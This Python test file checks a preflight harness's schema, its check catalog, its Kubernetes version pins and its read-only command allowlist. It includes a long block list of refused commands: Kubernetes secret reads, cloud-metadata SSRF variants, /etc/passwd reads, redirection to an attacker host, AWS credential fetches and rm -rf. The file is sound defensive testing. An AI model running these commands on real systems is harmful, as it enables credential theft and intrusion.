# Feature: WS0c
"""Schema, single read-only allowlist, ring-pin version, doc-parity, and CLI tests for preflight."""

from __future__ import annotations

import contextlib
import copy
import io
import json
from pathlib import Path
import shlex
import subprocess
import sys
import tempfile
import unittest
from typing import Any, Sequence

import yaml
from jsonschema import Draft202012Validator

HARNESS_DIR = Path(__file__).resolve().parents[1]
if str(HARNESS_DIR) not in sys.path:
    sys.path.insert(0, str(HARNESS_DIR))

import preflight  # noqa: E402

SCHEMA_PATH = preflight.DEFAULT_SCHEMA_PATH
CHECKS_PATH = preflight.DEFAULT_CHECKS_PATH
DOC_PATH = preflight.DEFAULT_DOC_PATH
PREFLIGHT_SCRIPT_PATH = HARNESS_DIR / "preflight.py"


class TestPreflightChecks(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.schema = preflight.load_schema()
        cls.data = preflight.load_checks()
        cls.doc_text = DOC_PATH.read_text(encoding="utf-8")

    def test_schema_valid_draft_2020_12_and_strict(self) -> None:
        Draft202012Validator.check_schema(self.schema)
        self.assertEqual(
            self.schema.get("$schema"),
            "https://json-schema.org/draft/2020-12/schema",
        )
        violations = preflight.collect_object_schemas_without_strict_additional_properties(
            self.schema
        )
        self.assertEqual(
            violations, [], f"object schemas missing additionalProperties: false -> {violations}"
        )
        # Read-only command validation lives in Python only (no duplicate schema regex).
        cmd_schema = self.schema["$defs"]["readOnlyProbe"]["properties"]["command"]
        self.assertNotIn("not", cmd_schema)

    def test_preflight_yaml_passes_all_invariants(self) -> None:
        errors = preflight.validate_preflight_dataset(self.data, self.schema)
        self.assertEqual(errors, [], "\n".join(errors))

    def test_doc_and_yaml_traceability_1_to_1_parity(self) -> None:
        errors = preflight.validate_doc_parity(self.doc_text, self.data)
        self.assertEqual(errors, [], "\n".join(errors))

    def test_namespace_sandbox_excluded_from_product_preflight(self) -> None:
        self.assertNotIn("namespace-sandbox", preflight.ALL_PROFILES)
        self.assertNotIn("namespace-sandbox", self.data["targetHosts"])
        for check in self.data["checks"]:
            self.assertNotIn("namespace-sandbox", check["appliesTo"])
            self.assertNotEqual(check["category"], "namespace-sandbox")

        proc = subprocess.run(
            [sys.executable, str(PREFLIGHT_SCRIPT_PATH), "--dry-run", "--profile", "namespace-sandbox"],
            capture_output=True,
            text=True,
            check=False,
        )
        self.assertNotEqual(proc.returncode, 0)

    # --- CLI --dry-run and --check-k8s-version tests ---

    def test_preflight_cli_dry_run_exits_zero(self) -> None:
        proc = subprocess.run(
            [sys.executable, str(PREFLIGHT_SCRIPT_PATH), "--dry-run"],
            capture_output=True,
            text=True,
            check=False,
        )
        self.assertEqual(proc.returncode, 0, proc.stderr)
        self.assertIn("preflight --dry-run: OK", proc.stdout)

    def test_preflight_cli_dry_run_product_profiles_json(self) -> None:
        expected_window = [f"{a}.{b}" for a, b in preflight.load_k8s_version_window()]
        expected_vc = ".".join(str(p) for p in preflight.load_pinned_vcluster_version())
        expected_helm = ".".join(str(p) for p in preflight.load_pinned_helm_version())
        for profile in ("standing-dev-host", "throwaway-probe-host", "production-host"):
            with self.subTest(profile=profile):
                buf = io.StringIO()
                with contextlib.redirect_stdout(buf):
                    rc = preflight.main(["--dry-run", "--profile", profile, "--json"])
                self.assertEqual(rc, 0)
                report = json.loads(buf.getvalue())
                self.assertEqual(report["status"], "OK")
                self.assertEqual(report["profile"], profile)
                self.assertGreater(report["applicableCount"], 0)
                self.assertEqual(
                    report["applicableCount"] + report["skippedCount"],
                    report["totalChecks"],
                )
                self.assertEqual(report["k8sVersionWindow"], expected_window)
                self.assertEqual(report["pinnedTools"]["vcluster"], expected_vc)
                self.assertEqual(report["pinnedTools"]["helm"], expected_helm)

    def test_preflight_cli_check_k8s_version_uses_runner_and_ring_pins(self) -> None:
        supported = preflight.load_k8s_version_window()
        in_window = supported[0]
        outside_old = (in_window[0], in_window[1] - 1)
        outside_new = (supported[-1][0], supported[-1][1] + 1)

        def _make_runner(ver: tuple[int, int]) -> preflight.CommandRunner:
            def _run(argv: Sequence[str]) -> preflight.CommandResult:
                self.assertEqual(preflight.validate_readonly_tokens(argv), [])
                return preflight.CommandResult(
                    0,
                    json.dumps(
                        {
                            "major": str(ver[0]),
                            "minor": str(ver[1]),
                            "gitVersion": f"v{ver[0]}.{ver[1]}.0",
                        }
                    ),
                    "",
                )

            return _run

        buf_ok = io.StringIO()
        with contextlib.redirect_stdout(buf_ok):
            rc_ok = preflight.main(["--check-k8s-version", "--json"], runner=_make_runner(in_window))
        self.assertEqual(rc_ok, 0)
        self.assertEqual(json.loads(buf_ok.getvalue())["check"]["status"], "PASS")

        for bad_ver in (outside_old, outside_new):
            with self.subTest(outside=bad_ver):
                buf_bad = io.StringIO()
                with contextlib.redirect_stdout(buf_bad):
                    rc_bad = preflight.main(
                        ["--check-k8s-version", "--json"], runner=_make_runner(bad_ver)
                    )
                self.assertEqual(rc_bad, 1)
                self.assertEqual(json.loads(buf_bad.getvalue())["check"]["status"], "FAIL")

    def test_preflight_cli_dry_run_rejects_planted_invalid_catalog_without_traceback(self) -> None:
        broken = copy.deepcopy(self.data)
        del broken["checks"][0]["id"]
        broken["checks"][1]["probe"]["command"] = "vcluster create sneaky -n slot"
        with tempfile.TemporaryDirectory() as tmpdir:
            bad_yaml = Path(tmpdir) / "bad.yaml"
            bad_yaml.write_text(yaml.safe_dump(broken), encoding="utf-8")
            proc = subprocess.run(
                [
                    sys.executable,
                    str(PREFLIGHT_SCRIPT_PATH),
                    "--dry-run",
                    "--checks",
                    str(bad_yaml),
                    "--doc",
                    str(DOC_PATH),
                ],
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertNotEqual(proc.returncode, 0)
            self.assertIn("FAILED", proc.stderr)
            self.assertNotIn("Traceback", proc.stderr)

    def test_preflight_malformed_schema_returns_clean_error(self) -> None:
        bad_schema = {
            "$schema": preflight.DRAFT_2020_12_URI,
            "type": 123,
        }
        errors = preflight.validate_preflight_dataset(self.data, bad_schema)
        self.assertTrue(any("invalid Draft 2020-12 schema" in e for e in errors), errors)

    # --- Ring-pin K8s window and deps.txt pinned version tests (no calendar-date flips) ---

    def test_k8s_version_window_derived_dynamically_from_ring_pins(self) -> None:
        # Real ring pins yield a non-empty sorted tuple of (major, minor) matching hostToVirtual.
        raw_pins = preflight.load_ring_pins()
        expected_minors = sorted(
            tuple(int(x) for x in k.split("."))
            for k in raw_pins["kubernetesCompatibilityMatrix"]["hostToVirtual"]
        )
        self.assertEqual(list(preflight.load_k8s_version_window()), expected_minors)

        # Updating a temporary ring-pins file changes the accepted window without code edits.
        with tempfile.TemporaryDirectory() as tmpdir:
            custom_pins = Path(tmpdir) / "pins.yaml"
            custom_pins.write_text(
                yaml.safe_dump(
                    {
                        "kubernetesCompatibilityMatrix": {
                            "hostToVirtual": {
                                "1.37": {"1.36": "tested"},
                                "1.38": {"1.37": "compatible"},
                            }
                        }
                    }
                ),
                encoding="utf-8",
            )
            self.assertEqual(preflight.load_k8s_version_window(custom_pins), ((1, 37), (1, 38)))
            outcome_ok = preflight.check_k8s_version_window(
                lambda _argv: preflight.CommandResult(
                    0, json.dumps({"major": "1", "minor": "37", "gitVersion": "v1.37.0"}), ""
                ),
                pins_path=custom_pins,
            )
            self.assertEqual(outcome_ok.status, "PASS", outcome_ok.detail)
            outcome_bad = preflight.check_k8s_version_window(
                lambda _argv: preflight.CommandResult(
                    0, json.dumps({"major": "1", "minor": "36", "gitVersion": "v1.36.0"}), ""
                ),
                pins_path=custom_pins,
            )
            self.assertEqual(outcome_bad.status, "FAIL", outcome_bad.detail)

    def test_k8s_version_window_guards_malformed_and_null_kubectl_json(self) -> None:
        bad_payloads = [
            "null",
            "[]",
            '"v1.35.0"',
            json.dumps({"major": None, "minor": "35", "gitVersion": "v1.35.0"}),
            json.dumps({"major": True, "minor": "35", "gitVersion": "v1.35.0"}),
            json.dumps({"major": {"nested": 1}, "minor": "35", "gitVersion": None}),
            "not-json",
        ]
        for raw in bad_payloads:
            with self.subTest(payload=raw):
                outcome = preflight.check_k8s_version_window(
                    lambda _argv, out=raw: preflight.CommandResult(0, out, "")
                )
                self.assertEqual(outcome.status, "FAIL")

    def test_pinned_tool_versions_read_from_ring_pins_and_deps_txt(self) -> None:
        # Matches whatever version the ring pins and deps.txt declare (and rejects drift).
        with tempfile.TemporaryDirectory() as tmpdir:
            pins_path = Path(tmpdir) / "pins.yaml"
            deps_path = Path(tmpdir) / "deps.txt"
            pins_path.write_text(
                yaml.safe_dump({"vclusterChart": {"version": "0.39.2"}}),
                encoding="utf-8",
            )
            deps_path.write_text(
                "chart | vcluster | 0.39.2 | 2026-11-10 | 11397 | loft-sh (org) | Apache-2.0 | pass | https://example.org/vc\n"
                "tool | helm | 3.24.0 | 2026-10-15 | 30468 | helm (org) | Apache-2.0 | pass | https://example.org/helm\n",
                encoding="utf-8",
            )
            self.assertEqual(
                preflight.load_pinned_vcluster_version(pins_path=pins_path, deps_path=deps_path),
                (0, 39, 2),
            )
            self.assertEqual(preflight.load_pinned_helm_version(deps_path=deps_path), (3, 24, 0))

            # Drift between ring pins and deps.txt fails closed.
            pins_path.write_text(
                yaml.safe_dump({"vclusterChart": {"version": "0.40.0"}}),
                encoding="utf-8",
            )
            with self.assertRaises(ValueError):
                preflight.load_pinned_vcluster_version(pins_path=pins_path, deps_path=deps_path)

    # --- Single Python read-only allowlist tests ---

    def test_single_readonly_allowlist_refuses_kubectl_secrets_flag_bypasses_and_mutations(
        self,
    ) -> None:
        refused_commands = [
            # Explicitly required secret-refusal cases (PR #26 finding 3).
            "kubectl get secret -o yaml",
            "kubectl get --raw /api/v1/namespaces/default/secrets",
            # Strict flag allowlist bypass attempts (global unknown value flags & combined short flags).
            "kubectl --profile-output get delete pod x",
            "kubectl --profile-output version get secret -o yaml",
            "kubectl get -Rf creds.yaml",
            "kubectl get -Rk ./secrets",
            "kubectl --unknown-flag get pods",
            "kubectl version get secret",
            # Additional secret/secrets bypass attempts.
            "kubectl get secrets",
            "kubectl get secrets -n kube-system -o json",
            "kubectl get pods,secrets -n default",
            "kubectl get secret/my-creds -n default -o yaml",
            "kubectl get secrets.v1/my-creds -n default",
            "kubectl describe secret my-creds -n default",
            "kubectl get -- secret -o yaml",
            "kubectl get --raw=/api/v1/namespaces/default/secrets",
            "kubectl get --raw /api/v1/secrets",
            "kubectl get --raw /api/v1/namespaces/default/secrets/token?watch=true",
            "kubectl get --raw /api/v1/namespaces/default/%73ecrets",
            "kubectl get --raw /api/v1/namespaces/default/%2573ecrets",
            "kubectl get --raw /api/v1/namespaces/../secrets",
            "kubectl get --raw /api/v1/namespaces/default/services/internal/proxy/admin",
            "kubectl --server https://attacker.example.invalid get pods",
            "kubectl --cache-dir /tmp/cache get pods",
            "kubectl get -f secret.yaml",
            "kubectl get -fsecret.yaml",
            "kubectl get -k ./secrets",
            # Mutating / impersonation / credential-reading commands.
            "kubectl -n kube-system delete pod target-pod",
            "kubectl --as get delete ns target-ns",
            "kubectl --as=system:admin get pods",
            "kubectl apply -f manifest.yaml",
            "kubectl auth reconcile -f rbac.yaml",
            "kubectl config view --raw",
            "helm install demo chart",
            "helm version --short",
            "vcluster create sneaky -n slot",
            "vcluster --version",
            "curl -fsS -X POST https://example.org/mutate",
            "curl -fsS -XPOST https://example.org/mutate",
            "curl -fsSXPOST https://example.org/mutate",
            "curl -fsSX DELETE https://example.org/mutate",
            "curl -fsSd 'x=1' https://example.org/mutate",
            "curl -fsS --data 'x=1' https://example.org/mutate",
            "curl -fsS --data-ascii 'x=1' https://example.org/mutate",
            "curl -fsS --json '{}' https://example.org/mutate",
            "curl -fsS -K /tmp/req.cfg https://example.org/mutate",
            "curl -fsS --config /tmp/req.cfg https://example.org/mutate",
            "curl -fsS -k https://example.org/insecure",
            "aws ec2 create-snapshot --volume-id vol-01234567",
            "aws --region eu-central-1 ec2 create-snapshot --volume-id vol-01234567",
            "aws --unknown-flag ec2 describe-instances",
            "aws secretsmanager get-secret-value --secret-id prod/db",
            "aws ssm get-parameter --name /prod/key --with-decryption",
            "aws ssm get-parameter-history --name /prod/db --with-decryption",
            "aws redshift get-cluster-credentials --cluster-identifier demo",
            "aws sso get-role-credentials --role-name admin --account-id example",
            "aws cognito-identity get-credentials-for-identity --identity-id demo",
            "aws ec2 get-password-data --instance-id i-0123456789abcdef0",
            "aws lightsail get-instance-access-details --instance-name demo",
            "aws ecr get-login-password --region eu-central-1",
            "kubectl get nodes -o go-template-file=/etc/passwd",
            "kubectl get nodes -o jsonpath-file=/tmp/x",
            "kubectl get nodes -o custom-columns-file=/tmp/x",
            "kubectl get nodes -o templatefile=/tmp/x",
            "kubectl get nodes --output=go-template-file=/etc/passwd",
            "kubectl get nodes -o=jsonpath-file=/tmp/x",
            "kubectl get nodes --output custom-columns-file=/tmp/x",
            "kubectl get nodes -o go-template-file",
            "kubectl get nodes -o go-template={{.metadata.name}}",
            "kubectl get nodes -o jsonpath=",
            'kubectl get nodes -o "jsonpath=   "',
            "kubectl get nodes -o custom-columns=",
            "kubectl get nodes -ojsonpath-file=/tmp/x",
            # Broad kubectl resources and disallowed subcommands / flags (configmap data, all, describe pods).
            "kubectl get all -A -o yaml",
            "kubectl get all -n default -o yaml",
            "kubectl get configmaps -A -o yaml",
            "kubectl get configmap -n default -o yaml",
            "kubectl get configmap -n default -o json",
            "kubectl get configmap -n default -o jsonpath='{.items[*].data}'",
            "kubectl get configmap -n default -o name -o yaml",
            "kubectl get configmap/foo -n default -o json",
            'kubectl get configmap -n "   " -o name',
            'kubectl get "configmap/ " -n default -o name',
            "kubectl get cm -n default -o yaml",
            "kubectl get configmap -n default",
            "kubectl describe pods -A",
            "kubectl describe nodes",
            "kubectl get pods -A -o yaml",
            "kubectl get pods -n default -o yaml",
            "kubectl get nodes -A -o json",
            "kubectl get nodes secret/my-secret",
            "kubectl get --raw /version nodes",
            "kubectl get --raw /api/v1/configmaps",
            "kubectl get --raw /api/v1/pods",
            # curl URL scheme, multi-URL, SSRF host (link-local, loopback, IMDSv6, 0.0.0.0/8, globbing, backslash), and -H @file.
            "curl -fsS",
            "curl https://ok.example file:///etc/passwd",
            "curl https://ok.example https://second.example",
            "curl file:///etc/passwd",
            "curl gopher://example.invalid/1",
            "curl dict://example.invalid:11211/stat",
            "curl http://example.invalid/health",
            "curl http://169.254.169.254/latest/meta-data/",
            "curl https://169.254.169.254/latest/meta-data/",
            "curl https://[fd00:ec2::254]/latest/meta-data/",
            "curl https://[fd00:ec2::23]/v1/credentials",
            "curl https://instance-data/latest/meta-data/",
            "curl https://instance-data.ec2.internal/latest/meta-data/",
            "curl https://instance-data.eu-central-1.compute.internal/latest/meta-data/",
            "curl https://169.254.169.25[4-4]/latest/meta-data/",
            "curl https://127.0.0.[1-1]/x",
            "curl https://localhos[t-t]/x",
            "curl https://api.example/path[1-2]",
            r"curl 'https://169.254.169.254\foo.example/latest/meta-data/'",
            "curl https://0.0.0.1/x",
            "curl https://0169.254.169.254/latest/meta-data/",
            "curl https://[fe80::1]/health",
            "curl https://127.0.0.1/x",
            "curl https://127.1/x",
            "curl https://2130706433/x",
            "curl https://0x7f000001/x",
            "curl https://0177.0.0.1/x",
            "curl https://[::1]/x",
            "curl https://[::ffff:127.0.0.1]/x",
            "curl https://[::ffff:7f00:1]/x",
            "curl https://[::ffff:169.254.169.254]/x",
            "curl https://[::ffff:a9fe:a9fe]/x",
            "curl https://[64:ff9b::169.254.169.254]/x",
            "curl https://[64:ff9b::a9fe:a9fe]/x",
            "curl https://0.0.0.0/x",
            "curl https://[::]/x",
            "curl https://localhost/x",
            "curl https://localhost./x",
            "curl https://sub.localhost/x",
            "curl -H @/etc/passwd https://api.example/health",
            "curl -H@/etc/passwd https://api.example/health",
            'curl -H " @/etc/passwd" https://api.example/health',
            "curl -fsSH @/etc/passwd https://api.example/health",
            "curl --header @/etc/passwd https://api.example/health",
            "curl --header=@/etc/passwd https://api.example/health",
            "curl --resolve api.example:443:169.254.169.254 https://api.example/health",
            "curl -L https://api.example/health",
            "curl --url file:///etc/passwd https://api.example/health",
            "curl -fsS https://{{identity.issuer}}/health",
            # aws post-action flags, --endpoint-url, --profile, --cli-input-*, file://, fileb://, http(s):// urlparam, unknown flags.
            "aws ec2 describe-instances --endpoint-url http://other.example",
            "aws --endpoint-url http://other.example ec2 describe-instances",
            "aws ec2 describe-instances --endpoint-url=http://other.example",
            "aws ec2 describe-instances --profile other",
            "aws --profile other ec2 describe-instances",
            "aws ec2 describe-instances --cli-input-json file:///tmp/x",
            "aws ec2 describe-instances --cli-input-yaml file:///tmp/x",
            "aws ec2 describe-instances --filters file:///tmp/x",
            "aws ec2 describe-instances --filters=file:///tmp/x",
            "aws ec2 describe-instances --filters Name=tag:k,Values=v file:///tmp/x",
            "aws ec2 describe-instances --filters fileb:///tmp/x",
            "aws ec2 describe-instances --filters http://169.254.169.254/latest/meta-data/",
            "aws ec2 describe-instances --query FILE:///etc/passwd",
            "aws ec2 describe-instances --unknown-flag foo",
            "aws ec2 describe-instances --region --output json",
            "aws ec2 describe-instances --no-paginate=true",
            "aws eks describe-cluster --name demo --export-arn foo",
            "aws eks describe-cluster --name file:///etc/passwd",
            "aws eks describe-cluster --name http://169.254.169.254/latest/meta-data/",
            'aws eks describe-cluster --name "   "',
            "aws bcm-data-exports get-export --region us-east-1 --export-arn fileb:///tmp/x",
            "aws bcm-data-exports get-export --region us-east-1 --export-arn https://attacker.example/ssrf",
            'aws bcm-data-exports get-export --region "us-east-1.evil.example#" --export-arn arn:aws:bcm-data-exports:us-east-1:example:export/demo',
            "aws ec2 describe-instances extra-positional",
            "kubectl get nodes > output.txt",
            "rm -rf /tmp/demo",
        ]
        for bad_cmd in refused_commands:
            with self.subTest(command=bad_cmd):
                cmd_errors = preflight.validate_readonly_command(bad_cmd)
                self.assertTrue(cmd_errors, f"allowlist failed to reject: {bad_cmd}")
                # Same allowlist guards runtime command execution.
                with self.assertRaises(preflight.ReadOnlyViolationError):
                    preflight.default_command_runner(shlex.split(bad_cmd))

        # Even for the one catalog entry that permits plain http:// (`core-host-ceiling-alerts`),
        # link-local/loopback/IMDSv6/globbing hosts and non-HTTP schemes remain strictly refused.
        for ssrf_cmd in (
            "curl -fsS http://169.254.169.254/latest/meta-data/",
            "curl -fsS http://169.254.169.25[4-4]/latest/meta-data/",
            "curl -fsS http://[fd00:ec2::254]/latest/meta-data/",
            "curl -fsS http://[fd00:ec2::23]/v1/credentials",
            "curl -fsS http://instance-data/latest/meta-data/",
            "curl -fsS http://instance-data.ec2.internal/latest/meta-data/",
            "curl -fsS http://instance-data.eu-central-1.compute.internal/latest/meta-data/",
            "curl -fsS http://127.0.0.1:9090/api/v1/rules",
            "curl -fsS http://localhost:9090/api/v1/rules",
            "curl -fsS file:///etc/passwd",
        ):
            with self.subTest(named_http_ssrf=ssrf_cmd):
                self.assertTrue(
                    preflight.validate_readonly_command(
                        ssrf_cmd, check_id="core-host-ceiling-alerts"
                    )
                )

        # Brace globbing must be refused even when allow_placeholders=True.
        self.assertTrue(
            preflight.validate_readonly_command(
                "curl -fsS https://example.invalid/{a,b}", allow_placeholders=True
            )
        )

    def test_single_readonly_allowlist_accepts_valid_kubectl_curl_and_aws_commands(self) -> None:
        accepted_commands = [
            # kubectl positive cases across output formats, --raw, type/name, and metadata-only configmap.
            "kubectl get --raw /version",
            "kubectl get --raw /apis/admissionregistration.k8s.io/v1",
            "kubectl get --raw /api/v1/nodes/worker-1/proxy/configz",
            "kubectl get nodes -o json",
            "kubectl get nodes -o yaml",
            "kubectl get nodes -o wide",
            "kubectl get nodes -o name",
            "kubectl get nodes -o jsonpath='{.items[*].metadata.name}'",
            "kubectl get nodes --output=custom-columns=NAME:.metadata.name",
            "kubectl get service/kubernetes endpoints/kubernetes -n default -o json",
            "kubectl get statefulset,daemonset,configmap -n spire-system -o name",
            "kubectl get deployment ebs-csi-controller -n kube-system -o json",
            # curl positive cases (HTTPS, safe inline headers).
            "curl -fsS --max-time 10 --cacert /etc/ssl/ca.crt https://api.example.invalid/version",
            'curl -fsSI --max-time 10 -H "Accept: application/json" https://registry.example.invalid/v2/',
            "curl -fsS --header=Accept:application/json https://id.example.invalid/.well-known/openid-configuration",
            # aws positive cases across all three allowlisted read-only cloud probes.
            "aws eks describe-cluster --name demo-cluster --query '{private:cluster.resourcesVpcConfig.endpointPrivateAccess}'",
            'aws ec2 describe-instances --filters "Name=tag:kubernetes.io/cluster/demo,Values=owned" "Name=instance-state-name,Values=running" --query \'Reservations[].Instances[].InstanceId\'',
            "aws bcm-data-exports get-export --region us-east-1 --export-arn arn:aws:bcm-data-exports:us-east-1:example:export/demo",
        ]
        for ok_cmd in accepted_commands:
            with self.subTest(command=ok_cmd):
                self.assertEqual(
                    preflight.validate_readonly_command(ok_cmd),
                    [],
                    f"allowlist unexpectedly rejected valid command: {ok_cmd}",
                )

        # Named plain-HTTP opt-in works ONLY for `core-host-ceiling-alerts` on non-loopback/non-link-local hosts.
        metrics_http = "curl -fsS --max-time 10 http://prom.tele-sys.svc:9090/api/v1/rules"
        self.assertEqual(
            preflight.validate_readonly_command(
                metrics_http, check_id="core-host-ceiling-alerts"
            ),
            [],
        )
        self.assertTrue(preflight.validate_readonly_command(metrics_http))
        self.assertTrue(
            preflight.validate_readonly_command(
                metrics_http, check_id="zentrale-git-forgejo-contract"
            )
        )

        # Every real catalog entry passes validate_readonly_command with allow_placeholders=True.
        for check in self.data["checks"]:
            cid = check["id"]
            cmd = check["probe"]["command"]
            with self.subTest(catalog_check=cid):
                self.assertEqual(
                    preflight.validate_readonly_command(
                        cmd, check_id=cid, allow_placeholders=True
                    ),
                    [],
                    f"catalog check {cid} failed read-only allowlist: {cmd}",
                )

    # --- Planted-fault catalog tests ---

    def test_planted_fault_invalid_schema_extra_property_rejected(self) -> None:
        broken = copy.deepcopy(self.data)
        broken["checks"][0]["unexpectedField"] = "boom"
        errors = preflight.validate_preflight_dataset(broken, self.schema)
        self.assertTrue(any("Additional properties are not allowed" in e for e in errors), errors)

    def test_planted_fault_invalid_schema_bad_category_and_readonly_false_rejected(self) -> None:
        broken = copy.deepcopy(self.data)
        broken["checks"][0]["category"] = "nonexistent-category"
        broken["checks"][0]["probe"]["readOnly"] = False
        errors = preflight.validate_preflight_dataset(broken, self.schema)
        self.assertTrue(any("nonexistent-category" in e for e in errors), errors)
        self.assertTrue(any("readOnly" in e for e in errors), errors)

    def test_planted_fault_missing_unverified_flag_on_u_fact_rejected(self) -> None:
        broken = copy.deepcopy(self.data)
        broken["checks"][0].pop("unverified", None)
        errors = preflight.validate_preflight_dataset(broken, self.schema)
        self.assertTrue(any("without unverified: true" in e for e in errors), errors)

    def test_planted_fault_missing_required_requirement_id_rejected(self) -> None:
        broken = copy.deepcopy(self.data)
        for check in broken["checks"]:
            check["requirements"] = [r for r in check["requirements"] if r != "U23"]
        errors = preflight.validate_preflight_dataset(broken, self.schema)
        self.assertTrue(any("U23" in e and "missing required" in e for e in errors), errors)

    def test_planted_fault_duplicate_check_id_rejected(self) -> None:
        broken = copy.deepcopy(self.data)
        dup = copy.deepcopy(broken["checks"][0])
        broken["checks"].append(dup)
        errors = preflight.validate_preflight_dataset(broken, self.schema)
        self.assertTrue(any("duplicate check id" in e for e in errors), errors)

    def test_planted_fault_mutating_verb_rejected(self) -> None:
        for bad_verb in ("apply", "delete", "patch", "create"):
            with self.subTest(verb=bad_verb):
                broken = copy.deepcopy(self.data)
                broken["checks"][0]["probe"]["verb"] = bad_verb
                errors = preflight.validate_preflight_dataset(broken, self.schema)
                self.assertTrue(
                    any("schema error" in e and "verb" in e for e in errors),
                    f"schema failed to reject verb {bad_verb}: {errors}",
                )
                self.assertTrue(
                    any("mutating or unknown verb" in e for e in errors),
                    f"semantic validator failed to reject verb {bad_verb}: {errors}",
                )

    def test_planted_fault_placeholder_mismatch_rejected(self) -> None:
        broken = copy.deepcopy(self.data)
        broken["checks"][0]["probe"]["command"] = "kubectl get node {{node.name}}"
        broken["checks"][0]["probe"]["parameters"] = []
        errors = preflight.validate_preflight_dataset(broken, self.schema)
        self.assertTrue(any("placeholders" in e for e in errors), errors)

    def test_planted_fault_doc_parity_drift_rejected(self) -> None:
        drifted_doc = self.doc_text.replace("`k8s-pod-security-admission`", "`wrong-check-id`")
        errors = preflight.validate_doc_parity(drifted_doc, self.data)
        self.assertTrue(any("traceability mismatch for U7" in e for e in errors), errors)

    # --- Gateway API v1 / TLSRoute v1 preflight check tests ---

    @staticmethod
    def _make_crd(
        name: str,
        *,
        served_versions: Sequence[str] = ("v1",),
        unserved_versions: Sequence[str] = (),
        established: Any = "True",
        terminating: str | None = None,
        channel: str | None = "standard",
        bundle_version: str | None = "v1.5.0",
        group: str = "gateway.networking.k8s.io",
    ) -> dict[str, Any]:
        annotations: dict[str, str] = {}
        if channel is not None:
            annotations["gateway.networking.k8s.io/channel"] = channel
        if bundle_version is not None:
            annotations["gateway.networking.k8s.io/bundle-version"] = bundle_version

        versions: list[dict[str, Any]] = [
            {"name": ver, "served": True, "storage": idx == 0}
            for idx, ver in enumerate(served_versions)
        ]
        versions.extend(
            {"name": ver, "served": False, "storage": False} for ver in unserved_versions
        )

        conditions: list[dict[str, Any]] = []
        if established is not None:
            conditions.append({"type": "Established", "status": established})
        if terminating is not None:
            conditions.append({"type": "Terminating", "status": terminating})

        metadata: dict[str, Any] = {"name": name}
        if annotations:
            metadata["annotations"] = annotations

        return {
            "apiVersion": "apiextensions.k8s.io/v1",
            "kind": "CustomResourceDefinition",
            "metadata": metadata,
            "spec": {"group": group, "versions": versions},
            "status": {"conditions": conditions},
        }

    def _make_gateway_crd_list(
        self,
        *,
        gateway_versions: Sequence[str] = ("v1",),
        gatewayclass_versions: Sequence[str] = ("v1",),
        tlsroute_versions: Sequence[str] = ("v1",),
        tlsroute_unserved_versions: Sequence[str] = (),
        channel: str | None = "standard",
        bundle_version: str | None = "v1.5.0",
    ) -> dict[str, Any]:
        return {
            "apiVersion": "v1",
            "kind": "List",
            "items": [
                self._make_crd(
                    "gateways.gateway.networking.k8s.io",
                    served_versions=gateway_versions,
                    channel=channel,
                    bundle_version=bundle_version,
                ),
                self._make_crd(
                    "gatewayclasses.gateway.networking.k8s.io",
                    served_versions=gatewayclass_versions,
                    channel=channel,
                    bundle_version=bundle_version,
                ),
                self._make_crd(
                    "tlsroutes.gateway.networking.k8s.io",
                    served_versions=tlsroute_versions,
                    unserved_versions=tlsroute_unserved_versions,
                    channel=channel,
                    bundle_version=bundle_version,
                ),
            ],
        }

    def test_gateway_api_crds_catalog_matches_probe_command_and_v1_contract(self) -> None:
        checks_by_id = {c["id"]: c for c in self.data["checks"]}
        self.assertNotIn("gateway-api-experimental-crds", checks_by_id)
        self.assertIn(preflight.GATEWAY_API_CRDS_CHECK_ID, checks_by_id)
        check = checks_by_id[preflight.GATEWAY_API_CRDS_CHECK_ID]
        self.assertEqual(
            shlex.split(check["probe"]["command"]),
            list(preflight.GATEWAY_API_CRDS_COMMAND),
        )
        self.assertEqual(
            preflight.validate_readonly_tokens(preflight.GATEWAY_API_CRDS_COMMAND),
            [],
        )
        self.assertIn("gateway.networking.k8s.io/v1", check["expectedInvariant"])
        self.assertIn("Standard or Experimental", check["expectedInvariant"])

    def test_gateway_api_crds_standard_channel_v1_without_alpha_passes(self) -> None:
        for bundle_version in ("v1.5.0", "v1.6.0"):
            with self.subTest(bundle_version=bundle_version):
                payload = self._make_gateway_crd_list(
                    gateway_versions=("v1",),
                    gatewayclass_versions=("v1",),
                    tlsroute_versions=("v1",),
                    channel="standard",
                    bundle_version=bundle_version,
                )

                def _run(
                    argv: Sequence[str], body: str = json.dumps(payload)
                ) -> preflight.CommandResult:
                    self.assertEqual(preflight.validate_readonly_tokens(argv), [])
                    self.assertEqual(list(argv), list(preflight.GATEWAY_API_CRDS_COMMAND))
                    return preflight.CommandResult(0, body, "")

                buf = io.StringIO()
                with contextlib.redirect_stdout(buf):
                    rc = preflight.main(["--check-gateway-api-crds", "--json"], runner=_run)
                self.assertEqual(rc, 0, buf.getvalue())
                report = json.loads(buf.getvalue())
                self.assertEqual(report["mode"], "live-gateway-api-crds")
                self.assertEqual(report["check"]["id"], preflight.GATEWAY_API_CRDS_CHECK_ID)
                self.assertEqual(report["check"]["status"], "PASS")
                self.assertIn("channel=standard", report["check"]["detail"])
                self.assertNotIn("v1alpha2", report["check"]["detail"])
                self.assertNotIn("v1alpha3", report["check"]["detail"])

        # Text output mode also passes cleanly.
        payload_text = self._make_gateway_crd_list(channel="standard", bundle_version="v1.6.0")
        buf_text = io.StringIO()
        with contextlib.redirect_stdout(buf_text):
            rc_text = preflight.main(
                ["--check-gateway-api-crds"],
                runner=lambda _argv: preflight.CommandResult(0, json.dumps(payload_text), ""),
            )
        self.assertEqual(rc_text, 0)
        self.assertIn("[PASS] gateway-api-crds:", buf_text.getvalue())

    def test_gateway_api_crds_experimental_channel_and_unannotated_v1_pass(self) -> None:
        cases = [
            ("experimental-v1-only", ("v1",), "experimental", "v1.6.0"),
            ("experimental-v1-and-alpha", ("v1", "v1alpha2", "v1alpha3"), "experimental", "v1.7.0"),
            ("no-channel-annotation", ("v1",), None, None),
        ]
        for label, tls_versions, channel, bundle in cases:
            with self.subTest(case=label):
                payload = self._make_gateway_crd_list(
                    gateway_versions=("v1", "v1beta1"),
                    gatewayclass_versions=("v1", "v1beta1"),
                    tlsroute_versions=tls_versions,
                    channel=channel,
                    bundle_version=bundle,
                )
                outcome = preflight.check_gateway_api_crds(
                    lambda _argv, body=json.dumps(payload): preflight.CommandResult(0, body, "")
                )
                self.assertEqual(outcome.status, "PASS", outcome.detail)

        # Verify against the real checked-in Gateway API CRD manifests (with Established=True).
